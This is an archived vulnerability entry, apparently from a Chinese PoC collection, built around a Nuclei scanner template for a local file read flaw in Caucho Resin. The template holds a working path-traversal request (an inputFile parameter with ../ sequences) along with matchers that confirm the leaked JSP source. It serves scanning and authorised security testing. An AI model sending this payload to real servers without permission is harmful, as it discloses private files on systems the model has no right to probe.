---
title: 'resin-inputfile-fileread: Caucho Resin LFR'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Caucho Resin LFR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/resin-inputfile-fileread.yaml
biupoc_url: https://poc.biu.life/ti/nsCnIHZLdiwbcjPGhmWTxkkiS1CZYVFZ-Wo0J9urULyvrf8cCZGjL0ApPrhYoWci04Nfy0bUOEa6YPoO1g
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/resin-inputfile-fileread.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://nvd.nist.gov/vuln/detail/CVE-2021-44138
- https://github.com/advisories/GHSA-4w2q-9hp2-vxj5
- https://www.exploit-db.com/exploits/26073
- https://github.com/zhibx/fscan-Intranet
- https://www.acunetix.com/vulnerabilities/web/resin-application-server-improper-limitation-of-a-pathname-to-a-restricted-directory-path-traversal-vulnerability-cve-2021-44138/
---

# resin-inputfile-fileread: Caucho Resin LFR

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nsCnIHZLdiwbcjPGhmWTxkkiS1CZYVFZ-Wo0J9urULyvrf8cCZGjL0ApPrhYoWci04Nfy0bUOEa6YPoO1g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Caucho Resin LFR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in Caucho Resin allows remote unauthenticated users to utilize the 'inputFile' variable to include the content of locally stored files and disclose their content.

## PoC

```yaml
id: resin-inputfile-fileread

info:
  name: Caucho Resin LFR
  author: princechaddha
  severity: high
  description: A vulnerability in Caucho Resin allows remote unauthenticated users to utilize the 'inputFile' variable to include the content of locally stored files and disclose their content.
  reference:
    - https://blkstone.github.io/2017/10/30/resin-attack-vectors/
  metadata:
    max-request: 1
  tags: resin,caucho,lfr,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/resin-doc/resource/tutorial/jndi-appconfig/test?inputFile=../../../../../index.jsp"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "%@ page session=\"false\" import=\"com.caucho.vfs.*, com.caucho.server.webapp.*\" %"
        part: body
# digest: 4b0a00483046022100a211b5d8551504ce85fce6cf4b71963da28de7a0fe9a7aad764fa267d089bbc3022100d841fce7ec4e90161b97399af18a2519436beceb28d6a00fa26db5c3abf91817:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_resin-inputfile-fileread-caucho-resin-lfr.yaml`](../../pocs/2025/2025_resin-inputfile-fileread-caucho-resin-lfr.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/resin-inputfile-fileread.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://nvd.nist.gov/vuln/detail/CVE-2021-44138
- https://github.com/advisories/GHSA-4w2q-9hp2-vxj5
- https://www.exploit-db.com/exploits/26073
- https://github.com/zhibx/fscan-Intranet
- https://www.acunetix.com/vulnerabilities/web/resin-application-server-improper-limitation-of-a-pathname-to-a-restricted-directory-path-traversal-vulnerability-cve-2021-44138/
